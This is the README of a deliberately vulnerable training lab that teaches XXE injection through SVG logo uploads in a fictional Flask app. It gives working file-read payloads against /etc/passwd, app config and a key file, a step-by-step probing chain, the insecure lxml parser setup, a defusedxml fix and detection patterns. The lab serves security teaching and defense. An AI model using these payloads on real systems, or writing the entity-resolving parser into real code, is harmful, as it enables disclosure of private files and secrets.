# Lab 08: XXE Injection (SVG Logo File Retrieval)

- **Vulnerability Category**: XML External Entity (XXE) injection via SVG upload
- **Difficulty**: Intermediate
- **Tech Stack**: Python 3.12 + Flask + lxml + defusedxml + Pillow + Gunicorn
- **Roadmap Category**: 12 — XXE Injection
- **Docker Profile**: `xxe-01`
- **Flag**: `FLAG{xxe_svg_l0g0_f1l3_r34d}`

---

## Scenario Overview

**Meridian Labs** lets workspace admins customize the product. Under
**Settings → Branding**, an admin uploads the logo that appears in navigation,
PDF statements, and approval emails. The upload accepts PNG, JPEG, and SVG.

SVG is XML, and the branding service parses it server-side to extract two
things:

- the `width` and `height` attributes, for layout metadata
- the `<title>` element, which becomes the logo's accessible alt text

You are signed in as **Robin Vance** (`robin.vance@meridian.io`), a workspace
admin. The company's billing exports are signed with a key stored outside the
web root:

```text
/srv/meridian/private/billing-export.key
```

Can you make the SVG parser read that file and return it as the logo title?

---

## Learning Objectives

By completing this lab you will be able to:

1. Recognize SVG as an XML parser sink, not just an image format.
2. Identify the exact parser configuration that enables XXE.
3. Progress from a harmless entity canary to arbitrary local file read.
4. Use source/config disclosure to discover a sensitive file path.
5. Prove the impact through a normal product response, not a contrived XML endpoint.
6. Fix the vulnerability without removing SVG support.

---

## The Product Flow

```text
Browser
  |  POST /api/branding/logo   (multipart: logo)
  v
Flask
  |- check the 1 MB limit
  |- identify PNG / JPEG / SVG
  |- PNG / JPEG -> Pillow verify -> re-encode -> store as .png
  |- SVG       -> XML parse -> extract <title>, width, height -> store as .svg
  v
JSON response
  { "ok": true, "logo_url": "/uploads/ab12cd34ef56.svg",
    "width": "240", "height": "64", "title": "Meridian Labs" }
  v
Branding page
  |- updates the logo preview
  |- shows the extracted alt text
  v
GET /uploads/ab12cd34ef56.svg
  |- served with nosniff + a sandbox CSP
```

The upload is a real product feature. The XXE happens inside the metadata
extractor, which is the believable part: the server has a legitimate reason to
parse the XML and return the title.

### Seeded accounts

| Email | Password | Role |
|---|---|---|
| `robin.vance@meridian.io` | `attacker123` | Workspace Admin |
| `alex.mercer@meridian.io` | `P@sswordVictim2026!` | Chief Financial Officer |

---

## The Root Cause (Developer Mindset)

The vulnerable branch in `app/server.py` uses lxml with entity resolution
enabled:

```python
from lxml import etree

parser = etree.XMLParser(
    resolve_entities=True,
    no_network=True,
    load_dtd=False,
    huge_tree=False,
)
root = etree.fromstring(data, parser=parser)
```

`no_network=True` is not a fix. It only blocks network schemes such as
`http://`. The `file://` scheme is local, so the parser still opens local files.
`load_dtd=False` does not help either: an **internal** DTD subset is part of the
document and is processed without loading an external DTD.

The application then reads the title:

```python
title_el = root.find(".//{http://www.w3.org/2000/svg}title")
title = "".join(title_el.itertext()).strip()
```

Because the parser already replaced the entity, `title` is now the contents of
the file named in the DTD.

### Why SVG is the right delivery mechanism

- SVG is a legitimate image format, so upload allowlists usually include it.
- It is XML, so it can carry a `DOCTYPE` and an internal DTD.
- Applications parse it for dimensions, thumbnails, sanitization, or metadata.
- Attackers often test JPEG/PHP polyglots and forget that the "image" is also a
  document.

### Why the response is enough

This is an **in-band** XXE. The extracted title is returned in the JSON
response and rendered in the **Extracted alt text** panel. No out-of-band
listener is needed.

---

## The Payload

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "file:///srv/meridian/private/billing-export.key">
]>
<svg xmlns="http://www.w3.org/2000/svg" width="160" height="40">
  <title>&xxe;</title>
</svg>
```

What happens inside lxml:

1. The parser reads the internal DTD.
2. It sees that `xxe` is a `SYSTEM` entity pointing at a local file.
3. It opens the file and substitutes its contents for `&xxe;`.
4. The application extracts the title text, now the key file.
5. The API returns the title and the settings page displays it.

The file is XML-safe: it contains only comments, base64, dashes, and the flag.
A file containing `<` or `&` would break the XML document, which is why a small
config file is often a better first target than a large binary.

---

## Discovering the Vulnerability

A real tester does not start with `file:///flag`. They move from observation to
a harmless proof and only then to file disclosure.

| # | Probe | Observation | What it proves |
|---|---|---|---|
| 1 | Upload a normal SVG with `<title>Meridian Labs</title>` | The title appears in the API response and the UI | The server parses SVG metadata |
| 2 | Upload malformed SVG | HTTP `400`, generic metadata error | An XML parser is involved |
| 3 | Upload an internal entity canary | The title becomes `XXE_CANARY_123` | Entity resolution is enabled |
| 4 | `SYSTEM "file:///etc/hostname"` | The title becomes the container hostname | Local file read |
| 5 | `SYSTEM "file:///etc/passwd"` | The title contains `root:x:0:0` | Arbitrary file disclosure |
| 6 | `SYSTEM "file:///app/config.py"` | `BILLING_EXPORT_KEY_PATH` is visible | Source/config disclosure |
| 7 | Read the discovered key path | The flag appears in the title | Objective achieved |
| 8 | Repeat in secure mode | HTTP `400`, no flag | The parser hardening works |

### Probe 1 — the output channel

```xml
<svg xmlns="http://www.w3.org/2000/svg" width="240" height="64">
  <title>Meridian Labs</title>
</svg>
```

The response is:

```json
{
  "ok": true,
  "title": "Meridian Labs",
  "width": "240",
  "height": "64",
  "format": "svg"
}
```

The title is reflected. That is the channel the exploit will use.

### Probe 2 — confirm the parser

```xml
<svg xmlns="http://www.w3.org/2000/svg" width="160" height="40">
  <title>Meridian
</svg>
```

The missing closing tag produces HTTP `400` and a metadata error. The server is
not merely storing bytes; it is parsing XML.

### Probe 3 — the harmless canary

Do not read a sensitive file to test whether entities work. Use a static value:

```xml
<?xml version="1.0"?>
<!DOCTYPE svg [
  <!ENTITY canary "XXE_CANARY_123">
]>
<svg xmlns="http://www.w3.org/2000/svg" width="160" height="40">
  <title>&canary;</title>
</svg>
```

If the response title is `XXE_CANARY_123`, entity expansion is enabled. If the
title stays literally `&canary;`, or the parser returns an undefined-entity
error, the application is not resolving attacker-defined entities.

### Probe 4 — local file read

```xml
<!ENTITY xxe SYSTEM "file:///etc/hostname">
```

A hostname in the title proves the parser is reading local files. The next
probe is a recognizable system file:

```xml
<!ENTITY xxe SYSTEM "file:///etc/passwd">
```

A title beginning with `root:x:0:0` proves arbitrary file disclosure for every
file the application process can read.

### Probe 5 — find the target

The settings page hints that billing exports are signed with a workspace key.
The application config reveals the exact path:

```xml
<!ENTITY xxe SYSTEM "file:///app/config.py">
```

The title contains:

```python
BILLING_EXPORT_KEY_PATH = "/srv/meridian/private/billing-export.key"
```

This is a realistic escalation: source and configuration disclosure turns a
blind guess into a precise target.

### Probe 6 — read the flag

```xml
<!ENTITY xxe SYSTEM "file:///srv/meridian/private/billing-export.key">
```

The title now contains:

```text
# Meridian billing export signing key
# FLAG{xxe_svg_l0g0_f1l3_r34d}
-----BEGIN PRIVATE KEY-----
...
```

The branding page shows the same value in **Extracted alt text**.

---

## Manual Reproduction

1. Start the lab in vulnerable mode and open `http://127.0.0.1:8081`.
2. Sign in with `robin.vance@meridian.io` / `attacker123`.
3. Open **Settings → Branding**.
4. Upload a normal SVG and confirm the title appears.
5. Save this file as `logo.svg`:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "file:///srv/meridian/private/billing-export.key">
]>
<svg xmlns="http://www.w3.org/2000/svg" width="160" height="40">
  <title>&xxe;</title>
</svg>
```

6. Upload it. The response JSON and the **Extracted alt text** panel contain the
   flag.

You can also post directly with `curl` after logging in, or use
`exploit.py`, which performs the entire chain and verifies the result.

---

## Automated Verification

```bash
python labs/12-xxe-injection/xxe-01-file-retrieval/exploit.py \
  --url http://127.0.0.1:8081 \
  --expected-mode vulnerable
```

The verifier:

1. reads `X-Lab-Mode` and confirms the target is Meridian
2. checks that a wrong password is rejected
3. signs in as Robin and opens the branding page
4. uploads a clean SVG and asserts the title/dimensions
5. uploads a clean PNG and asserts the raster path still works
6. uploads malformed XML and expects a clean `400`
7. uploads an internal entity canary and observes whether it expands
8. in vulnerable mode, reads `/etc/passwd`, `/app/config.py`, and the key file
9. in secure mode, asserts every file-read payload is rejected and the flag is
   absent
10. confirms the leaked title is persisted in the settings page

Secure mode:

```bash
python labs/12-xxe-injection/xxe-01-file-retrieval/exploit.py \
  --url http://127.0.0.1:8081 \
  --expected-mode secure
```

Through Nginx Basic Auth:

```bash
python labs/12-xxe-injection/xxe-01-file-retrieval/exploit.py \
  --url https://lab.example.com \
  --basic-auth student:password \
  --expected-mode vulnerable
```

`--expected-mode` is optional. Without it, the verifier auto-detects the mode
from the canary behavior and checks that the target behaves consistently with
its `X-Lab-Mode` header.

If Nginx sits in front of the lab, allow the multipart upload through with
`client_max_body_size 2m;` in the server or location block. The application
still enforces its own 1 MB logo cap.

---

## Secure Mode (The Fix)

Secure mode keeps SVG support and changes the parser:

```python
import xml.etree.ElementTree as StdET

from defusedxml import DefusedXmlException
from defusedxml import ElementTree as DefusedET

upper = data.upper()
if b"<!DOCTYPE" in upper or b"<!ENTITY" in upper:
    raise UnsafeXMLError("Unsafe XML: DTDs and entities are not allowed.")

try:
    root = DefusedET.fromstring(data, forbid_dtd=True)
except (DefusedXmlException, StdET.ParseError):
    raise UnsafeXMLError("Unsafe XML: DTDs and entities are not allowed.")
```

`forbid_dtd=True` blocks the internal DTD before entity resolution can happen.
`forbid_entities` and `forbid_external` are enabled by default in defusedxml.
Normal SVGs parse exactly as before.

### Why a string check alone is not enough

The explicit `<!DOCTYPE` / `<!ENTITY` check gives a clear product error, but it
is not the security boundary. Encodings, whitespace, and parser differences can
turn a denylist into a bypass. The security boundary is the hardened parser
configuration. The string check is defense-in-depth and improves the error
message.

### Defense-in-depth in secure mode

- **1 MB upload cap** in both modes, plus a 2 MB request cap.
- **Content-type and magic-byte agreement**: a file declared as PNG must have a
  PNG signature; an XML document cannot sneak in under `image/png`.
- **Raster re-encoding**: PNG/JPEG files are decoded and re-encoded through
  Pillow instead of being trusted.
- **SVG root validation**: the parsed document must actually be an `<svg>`.
- **Random storage names** outside `static/` and templates.
- **Upload responses** carry `X-Content-Type-Options: nosniff` and
  `Content-Security-Policy: sandbox; default-src 'none'`.
- **HTML responses** in secure mode carry a restrictive CSP.
- **Least privilege**: the container runs as an unprivileged user. The key is
  group-readable by the application group because the fictional billing worker
  shares that group; it is not world-readable and no web route serves it.

Removing SVG support entirely would also stop this payload, but it avoids the
lesson. The correct fix is to parse untrusted XML with DTDs and entities
disabled.

---

## Vulnerable vs. Secure

| Behavior | Vulnerable | Secure |
|---|---|---|
| Clean SVG title extraction | `200` | `200` |
| Clean PNG upload | `200` | `200` |
| Malformed XML | `400` | `400` |
| Internal entity canary | expands | `400` |
| `file:///etc/passwd` | leaks | `400` |
| `file:///app/config.py` | leaks | `400` |
| Billing key | leaks flag | `400` |
| Declared type vs. content mismatch | may be parsed as SVG | `415` |

The verifier checks the canary in both modes before deciding which branch to
run. That prevents a header-only mode spoof from producing a false pass.

---

## Detection and Monitoring

On the server side, the malicious request looks like an ordinary authenticated
logo upload. Detection points:

- `<!DOCTYPE`, `<!ENTITY`, `SYSTEM`, `PUBLIC`, or `file://` inside uploaded SVG.
- XML parser errors mentioning undefined or failed external entities.
- The application process opening files it normally never reads.
- Unexpectedly large or multi-line values in an "alt text" or "title" field.
- SVG uploads whose magic bytes disagree with the declared content type.

A WAF rule can help, but it is not a fix. The application must not hand
attacker-controlled XML to a parser that resolves entities.

---

## Real-World Context

XXE is tracked as **CWE-611: Improper Restriction of XML External Entity
Reference**. The OWASP **XML External Entity Prevention Cheat Sheet** recommends
disabling DTDs, external entities, and external DTD loading for all
untrusted XML.

SVG uploads are a classic XXE entry point because the file is both an image and
an XML document. The same pattern appears in:

- image and avatar processors that extract SVG metadata
- document importers (DOCX, XLSX, SVG, XML configs)
- SOAP and XML APIs
- feed readers and sitemap importers

The important lesson is not "never use lxml." lxml is a capable, widely used
library. The bug is enabling entity resolution on attacker-controlled input and
then reflecting the parsed result. The secure implementation uses the same
product flow with a parser configured for untrusted data.

This lab is intentionally **in-band**. A blind variant, where the title is not
reflected, needs an out-of-band listener and an external DTD. That is the focus
of the planned second XXE lab.

---

## Project Layout

```text
labs/12-xxe-injection/xxe-01-file-retrieval/
├── README.md
├── exploit.py
├── docker-compose.lab.yml
└── app/
    ├── Dockerfile
    ├── requirements.txt
    ├── .dockerignore
    ├── server.py
    ├── config.py
    ├── private/
    │   └── billing-export.key
    ├── static/
    │   ├── style.css
    │   ├── branding.css
    │   ├── branding.js
    │   └── meridian-mark.svg
    ├── templates/
    │   ├── landing.html
    │   ├── login.html
    │   ├── dashboard.html
    │   ├── settings_branding.html
    │   └── partials/
    │       ├── sidebar.html
    │       └── topbar.html
    └── uploads/          # runtime storage, writable by appuser
```

The Dockerfile moves the key to `/srv/meridian/private/`, removes the original
`private/` directory from the web root, and makes the key readable only by the
application group.

---

## Running the Lab

### Standalone compose

From this directory:

```bash
# Vulnerable
MODE=vulnerable docker compose -f docker-compose.lab.yml up --build

# Secure
MODE=secure docker compose -f docker-compose.lab.yml up --build
```

Open `http://127.0.0.1:8081`.

### Root orchestrator

Set the mode in the repository root `.env`:

```ini
MODE=vulnerable
PORT=8081
HOST_BIND_IP=127.0.0.1
```

Then:

```bash
make up LAB=xxe-01
make test LAB=xxe-01
```

For secure mode, change `.env` to `MODE=secure`, rebuild, and run the verifier
with `--expected-mode secure`.

### Rebuilding after a mode change

The mode is passed as an environment variable. Recreate the container after
editing `.env`:

```bash
docker compose --env-file .env --profile xxe-01 up --build -d
```

or:

```bash
make reset LAB=xxe-01
```

---

## Troubleshooting

| Symptom | Likely cause |
|---|---|
| `401` from the verifier | Nginx Basic Auth is enabled; pass `--basic-auth user:password` |
| `Target reports SECURE, but VULNERABLE was expected` | `.env` still has `MODE=secure`; rebuild the container |
| Clean SVG returns `400` | The file is not valid XML or the root is not `<svg>` |
| Canary does not expand in vulnerable mode | The container was built with the wrong mode or the parser branch was modified |
| `file://` entity returns `400` | The target file does not exist, is unreadable, or contains XML-breaking characters |
| Flag missing from the key file | The image was built from a different fixture; rebuild |
| Port already in use | Another lab is using host port `8081`; only one lab runs at a time |
| `413` through Nginx for a small logo | Nginx `client_max_body_size` is below the 2 MB request cap; set it to at least `2m` |

The `X-Lab-Mode` header is a lab testing aid. A real production application
would not advertise its security mode.

---

## Ethics

Run these tests only against systems you own or have explicit authorization to
test. Start with harmless files such as `/etc/hostname`, avoid reading real
customer data, and report findings responsibly. This lab is self-contained; the
only intended target is the synthetic billing key fixture.
